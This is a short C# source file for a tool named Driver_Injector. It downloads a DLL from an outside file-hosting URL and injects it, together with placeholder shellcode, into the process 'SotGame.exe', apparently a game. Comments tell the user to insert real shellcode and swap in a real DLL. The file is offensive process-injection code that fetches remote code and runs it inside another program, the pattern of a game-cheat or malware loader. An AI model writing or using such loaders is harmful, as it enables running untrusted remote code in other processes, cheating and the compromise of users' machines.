using System;
using Driver_Injector.Net;

namespace Driver_Injector
{
    public class Program
    {
        static async Task Main(string[] args)
        {
            Driver_Injector.Injector.Inject inject = new Driver_Injector.Injector.Inject();

            byte[] shellcode = new byte[] // PUT HERE REAL SHELLCODE ( empty bytes for our dll, allocate memory in process, call loadlibiaryA)
            {
                0x00, 0x00
            };

            byte[] dllBytes = await FileDownloader.DownloadFileAsBytesAsync("https://files.catbox.moe/bqwr9s.dll"); // EXAMPLE SOT DLL! CHANGE TO REAL!

            inject.ExecuteShellcode("SotGame.exe", shellcode, dllBytes); 
        }
    }
}